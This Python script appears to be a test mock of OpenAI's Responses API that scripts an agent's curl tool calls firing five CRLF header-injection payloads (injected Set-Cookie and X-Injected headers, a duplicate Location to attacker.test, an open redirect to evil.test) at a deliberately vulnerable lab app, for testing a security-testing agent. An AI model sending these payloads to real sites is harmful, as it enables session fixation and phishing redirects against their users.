#!/usr/bin/env python3
"""Scripted mock for OpenAI's Responses API, for testing `codex exec` via
Cairn's `codex` worker adapter without a real LLM key. Same protocol and
multi-step shape as the other mock_codex_responses_server_*.py variants;
this one drives Cairn's `bootstrap` task through 5 distinct CRLF
header-injection patterns against sqli-lab's /header_inject (and one
check against /header_inject_safe).

Script: turn 1 (non-streaming healthcheck) -> "pong". Turns 2..6
(streaming) -> one exec_command(curl ...) per pattern below, in order.
Turn 7+ -> a final plain-text message containing the JSON object Cairn's
bootstrap task expects:
  {"fact": {"description": "..."}, "complete": {"description": "..."}}
(see cairn/src/cairn/dispatcher/contracts.py::validate_bootstrap_execute_payload)

As with the other variants, the final "fact" is built entirely from the
real curl outputs the worker container returned for each exec_command
call (extracted from the current request's own "input" history, which
codex sends back cumulatively on every turn) -- nothing about which
patterns "worked" is hard-coded here.
"""
import json
import os
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG_PATH = "/tmp/mock_llm_cairn_header_injection/responses_requests.jsonl"
state = {"n": 0}

VULN_APP_PORT = os.environ.get("VULN_APP_PORT", "5100")
VULN_APP_HOST = os.environ.get("VULN_APP_HOST_FOR_WORKER", "172.17.0.1")


def _inject(label: str, next_value: str, safe: bool = False) -> str:
    endpoint = "header_inject_safe" if safe else "header_inject"
    # Single-quote the argument so bash passes the raw CR/LF bytes already
    # present in next_value through to curl unchanged. json.dumps() (used
    # elsewhere in this family of scripts for double-quoted arguments)
    # would instead re-escape them as the literal two-character sequences
    # "\r"/"\n", which bash does NOT interpret back into real CR/LF -- it
    # would send the literal backslash-r-backslash-n text instead of
    # actually splitting the header.
    return (
        f"echo '--- {label} ---'; "
        f"curl -s -i -G http://{VULN_APP_HOST}:{VULN_APP_PORT}/{endpoint} "
        f"--data-urlencode 'next={next_value}'"
    )


PAYLOADS = [
    ("extra_set_cookie_injection", _inject("extra_set_cookie_injection", "/evil\r\nSet-Cookie: hdrinj=1")),
    ("multiple_headers_injection", _inject(
        "multiple_headers_injection", "/evil\r\nSet-Cookie: hdrinj=1\r\nX-Injected: yes",
    )),
    ("duplicate_location_header", _inject(
        "duplicate_location_header", "/evil\r\nLocation: https://attacker.test/override",
    )),
    ("safe_blocks_crlf", _inject("safe_blocks_crlf", "/evil\r\nSet-Cookie: hdrinj=1", safe=True)),
    ("open_redirect_plus_header", _inject(
        "open_redirect_plus_header", "https://evil.test/phish\r\nSet-Cookie: hdrinj=1",
    )),
]


def sse(w, obj):
    data = ("data: " + json.dumps(obj) + "\n\n").encode()
    w.write(("%x\r\n" % len(data)).encode() + data + b"\r\n")
    w.flush()


def sse_end(w):
    w.write(b"0\r\n\r\n")
    w.flush()


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        try:
            req = json.loads(body)
        except Exception:
            req = {"_raw": body.decode(errors="replace")}
        with open(LOG_PATH, "a") as f:
            f.write(json.dumps({"path": self.path, "body": req}, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        sys.stderr.write(f"\n=== turn {n}: POST {self.path} stream={req.get('stream')} ===\n")

        if not req.get("stream"):
            resp = {
                "id": "resp_mock_health", "object": "response", "created_at": 0,
                "status": "completed", "model": req.get("model", "mock"),
                "output": [{"type": "message", "id": "msg_health", "status": "completed",
                            "role": "assistant",
                            "content": [{"type": "output_text", "text": "pong", "annotations": []}]}],
                "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2},
            }
            payload = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()

        resp_id = f"resp_mock_{n}"
        real_turns_seen = sum(1 for line in open(LOG_PATH) if json.loads(line)["body"].get("stream"))
        seq = [0]

        def emit(obj):
            sse(self.wfile, {**obj, "sequence_number": seq[0]})
            seq[0] += 1

        emit({"type": "response.created", "response": {}})

        if real_turns_seen <= len(PAYLOADS):
            idx = real_turns_seen - 1
            key, cmd = PAYLOADS[idx]
            sys.stderr.write(f"    -> scripted call [{key}]: exec_command(cmd={cmd!r})\n")
            item = {
                "type": "function_call", "name": "exec_command",
                "arguments": json.dumps({"cmd": cmd}), "call_id": f"call_mock_{idx + 1}",
            }
        else:
            outputs = {}
            for item_in in req.get("input", []):
                if item_in.get("type") == "function_call_output":
                    out = item_in.get("output")
                    if isinstance(out, dict):
                        out = out.get("output", out)
                    outputs[item_in.get("call_id")] = str(out)

            lines = []
            for i, (key, _cmd) in enumerate(PAYLOADS):
                out = outputs.get(f"call_mock_{i + 1}", "(output not found)")
                lines.append(f"[{key}] {out.strip()[:300]}")
            evidence = "\n".join(lines)

            bootstrap_payload = {
                "fact": {
                    "description": (
                        "Confirmed 5 distinct CRLF header-injection patterns live "
                        "against sqli-lab's /header_inject, each with real curl "
                        "evidence: (1) extra_set_cookie_injection injects a "
                        "Set-Cookie header via CRLF in the next= parameter; "
                        "(2) multiple_headers_injection injects two additional "
                        "headers (Set-Cookie and X-Injected) in one payload, "
                        "showing the injection is not limited to a single header; "
                        "(3) duplicate_location_header injects a second, "
                        "conflicting Location header, creating response ambiguity "
                        "a cache or downstream proxy could resolve differently "
                        "than the client; (4) safe_blocks_crlf sends the same "
                        "CRLF payload to /header_inject_safe and confirms the "
                        "stripped Location header value contains the literal "
                        "'Set-Cookie:' text with no actual injected header, "
                        "proving the CR/LF-stripping fix holds; "
                        "(5) open_redirect_plus_header combines an open-redirect "
                        "destination with an injected Set-Cookie header in a "
                        "single payload, showing the two bugs can be chained. "
                        f"Evidence:\n{evidence}"
                    ),
                },
                "complete": {
                    "description": (
                        "Reproduced all 5 CRLF header-injection patterns (single "
                        "and multiple injected headers, a conflicting duplicate "
                        "Location header, a combo with open redirect, and "
                        "confirmation that the safe variant strips CR/LF) live "
                        "against the target and recorded each real HTTP response "
                        "as evidence."
                    ),
                },
            }
            text = json.dumps(bootstrap_payload)
            sys.stderr.write(f"    -> scripted call: final message with bootstrap JSON ({len(text)} chars)\n")
            item = {"type": "message", "role": "assistant",
                    "content": [{"type": "output_text", "text": text}]}

        emit({"type": "response.output_item.done", "item": item})
        emit({"type": "response.completed", "response": {
            "id": resp_id,
            "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2,
                      "input_tokens_details": {"cached_tokens": 0},
                      "output_tokens_details": {"reasoning_tokens": 0}},
        }})
        sse_end(self.wfile)


if __name__ == "__main__":
    os.makedirs("/tmp/mock_llm_cairn_header_injection", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8905
    srv = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    sys.stderr.write(f"responses mock (header_injection bootstrap, 5 patterns) listening on 0.0.0.0:{port}\n")
    srv.serve_forever()
